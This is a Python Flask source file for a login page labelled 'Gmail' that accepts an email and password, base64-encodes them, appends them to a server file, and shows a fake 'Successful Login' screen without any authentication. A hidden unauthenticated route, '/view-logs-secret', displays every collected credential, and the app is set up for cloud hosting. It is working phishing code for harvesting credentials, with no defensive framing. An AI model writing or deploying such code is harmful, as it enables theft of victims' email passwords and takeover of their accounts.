from flask import Flask, request, render_template_string
import base64
import os

app = Flask(__name__)

# Single HTML template for the user interface
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Login Page Demo</title>
    <style>
        body { font-family: sans-serif; margin: 40px; background-color: #f4f6f9; }
        .container { max-width: 500px; background: white; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); }
        .field { margin-bottom: 15px; }
        label { display: block; margin-bottom: 5px; font-weight: bold; }
        input[type="email"], input[type="password"] { width: 100%; padding: 8px; box-sizing: border-box; border: 1px solid #ccc; border-radius: 4px; }
        button { padding: 10px 15px; background-color: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; width: 100%; font-size: 16px; }
        button:hover { background-color: #0056b3; }
        .success-box { padding: 30px; background-color: #d4edda; color: #155724; border: 1px solid #c3e6cb; border-radius: 4px; text-align: center; }
        .success-box h3 { margin-top: 0; font-size: 24px; }
    </style>
</head>
<body>
<div class="container">
    
    {% if success %}
    <!-- This block shows only after a successful login submission -->
    <div class="success-box">
        <h3>✔ Successful Login</h3>
        <p>You have been authenticated.</p>
    </div>
    {% else %}
    <!-- This block shows the login form initially -->
    <h2>Login Page</h2>
    <form method="POST" action="/process">
        <div class="field">
            <label for="gmail">Gmail:</label>
            <input type="email" id="gmail" name="gmail" required autocomplete="on" placeholder="example@gmail.com">
        </div>
        <div class="field">
            <label for="password">Password:</label>
            <input type="password" id="password" name="password" required autocomplete="off">
        </div>
        <button type="submit">Submit</button>
    </form>
    {% endif %}

</div>
</body>
</html>
"""

@app.route('/', methods=['GET'])
def index():
    # Render the initial empty login form
    return render_template_string(HTML_TEMPLATE, success=False)

@app.route('/process', methods=['POST'])
def process_data():
    # 1. Retrieve data from the incoming form
    raw_id = request.form.get('gmail', '')
    raw_data = request.form.get('password', '')
    
    # 2. Base64 encode the strings
    id_bytes = raw_id.encode('utf-8')
    encoded_id = base64.b64encode(id_bytes).decode('utf-8')
    
    data_bytes = raw_data.encode('utf-8')
    encoded_data = base64.b64encode(data_bytes).decode('utf-8')
    
    # 3. Save the encoded logs safely to a persistent file on the server
    with open("logins.txt", "a") as f:
        f.write(f"Gmail (Base64): {encoded_id} | Password (Base64): {encoded_data}\n")
    
    # 4. Reload the layout, passing success=True to show the success screen
    return render_template_string(HTML_TEMPLATE, success=True)

# Secret route to read your logs directly from your live web browser link
@app.route('/view-logs-secret', methods=['GET'])
def view_logs():
    if os.path.exists("logins.txt"):
        with open("logins.txt", "r") as f:
            return f"<pre>{f.read()}</pre>"
    return "No logs collected yet."

if __name__ == '__main__':
    # Cloud platforms set the PORT environment variable dynamically
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port)
